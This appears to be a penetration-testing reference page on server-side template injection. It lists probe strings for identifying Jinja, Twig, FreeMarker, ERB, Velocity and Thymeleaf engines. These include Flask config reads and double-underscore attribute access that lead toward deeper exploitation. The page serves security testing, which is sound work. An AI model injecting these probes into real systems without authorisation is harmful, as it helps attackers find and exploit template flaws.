---
title: SSTI
description: >-
  Template evaluation probes and engine-specific syntax for identifying server-side expression rendering and exposed template context.
icon: file-code
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# SSTI

## SSTI — Engine Detection & Template Context

{% hint style="info" %}
**What is SSTI?**

Server-Side Template Injection occurs when input is compiled as template source rather than passed as a template variable. Arithmetic probes help distinguish expression evaluation from plain reflection, but several engines share delimiters. Confirm the engine and its context before using engine-specific attributes, methods, or extensions.
{% endhint %}

<details open>

<summary>Evaluation Controls</summary>

Submit probes separately and compare with literal text. A rendered number is evidence only when the response changes in a way consistent with template evaluation.

{% code title="Jinja or Twig arithmetic candidate" overflow="wrap" %}
```text
{{ 6 * 8 }}
```
{% endcode %}

{% code title="FreeMarker expression candidate" overflow="wrap" %}
```text
${6 * 8}
```
{% endcode %}

{% code title="ERB expression candidate" overflow="wrap" %}
```text
<%= 6 * 8 %>
```
{% endcode %}

{% code title="Velocity expression candidate" overflow="wrap" %}
```text
#set($probe = 6 * 8)$probe
```
{% endcode %}

{% code title="Plain-text control" overflow="wrap" %}
```text
SSTI_MARKER_6_times_8
```
{% endcode %}

</details>

<details open>

<summary>Jinja Context</summary>

These expressions require Jinja rendering. Attribute availability depends on the objects exposed by the application and sandbox policy.

{% code title="Use a string method through Jinja" overflow="wrap" %}
```text
{{ 'ssti_marker'.upper() }}
```
{% endcode %}

{% code title="Calculate a list length" overflow="wrap" %}
```text
{{ [2, 4, 8] | length }}
```
{% endcode %}

{% code title="Differentiate multiplication semantics" overflow="wrap" %}
```text
{{ 6 * '8' }}
```
{% endcode %}

Jinja repeats the string; other engines may coerce values or reject the expression.

{% code title="Read a Flask configuration value" overflow="wrap" %}
```text
{{ config.get('DEBUG') }}
```
{% endcode %}

Flask commonly exposes config in its template context; plain Jinja does not automatically do so.

{% code title="Observe the class of an exposed object" overflow="wrap" %}
```text
{{ config.__class__.__name__ }}
```
{% endcode %}

Requires config to exist and attribute access to be permitted. Sandboxed environments may reject double-underscore attributes.

</details>

<details open>

<summary>Twig & FreeMarker</summary>

Shared delimiters do not identify an engine. Compare results from distinct filters or built-ins.

{% code title="Twig upper filter" overflow="wrap" %}
```text
{{ 'ssti_marker'|upper }}
```
{% endcode %}

{% code title="Twig array length" overflow="wrap" %}
```text
{{ [2, 4, 8]|length }}
```
{% endcode %}

{% code title="FreeMarker string built-in" overflow="wrap" %}
```text
${"ssti_marker"?upper_case}
```
{% endcode %}

{% code title="FreeMarker numeric formatting" overflow="wrap" %}
```text
${(6 * 8)?c}
```
{% endcode %}

{% code title="FreeMarker version value" overflow="wrap" %}
```text
${.version}
```
{% endcode %}

This special variable is FreeMarker-specific; a literal response suggests the expression was not rendered.

</details>

<details open>

<summary>Ruby & Java Template Syntax</summary>

Expressions execute with the features supplied by their template engine, not by the delimiter alone.

{% code title="ERB string transformation" overflow="wrap" %}
```text
<%= "ssti_marker".upcase %>
```
{% endcode %}

{% code title="ERB bounded range rendering" overflow="wrap" %}
```text
<%= (1..3).to_a.join("-") %>
```
{% endcode %}

{% code title="Velocity variable assignment" overflow="wrap" %}
```text
#set($probe = "SSTI_MARKER")$probe
```
{% endcode %}

{% code title="Thymeleaf text inlining" overflow="wrap" %}
```text
[[${6 * 8}]]
```
{% endcode %}

Requires Thymeleaf text inlining and an expression-enabled context; this is not general JSP syntax.

</details>

